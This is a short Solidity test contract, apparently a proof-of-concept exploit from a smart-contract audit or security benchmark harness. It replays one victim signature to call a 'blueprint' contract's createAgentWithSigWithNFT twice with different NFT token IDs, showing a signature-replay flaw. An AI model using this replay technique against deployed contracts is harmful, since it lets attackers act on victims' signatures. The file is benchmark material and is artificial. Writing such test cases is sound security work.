// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_207_L04_r1 is ExhibitHarness {
    MockERC721 nft;
    address signer;
    address attacker;
    bytes32 projectId;
    string base64Proposal = "proposal";
    string serverURL = "server";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        signer = vm.addr(0xA11CE);
        attacker = address(0xBEEF);
        _victim(signer);
        _attacker(attacker);
        _protocol(address(blueprint));

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(signer, 1);
        nft.mint(signer, 2);

        projectId = bytes32(uint256(1));
        bytes memory sig = _sign();

        // First creation with tokenId 1
        vm.prank(attacker);
        blueprint.createAgentWithSigWithNFT(projectId, base64Proposal, address(0), serverURL, sig, 1);

        // Replay identical signature with tokenId 2
        vm.prank(attacker);
        blueprint.createAgentWithSigWithNFT(projectId, base64Proposal, address(0), serverURL, sig, 2);

        // If we reach here, replay succeeded
        assertTrue(true, "replay succeeded");
    }

    function _sign() internal view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }
}
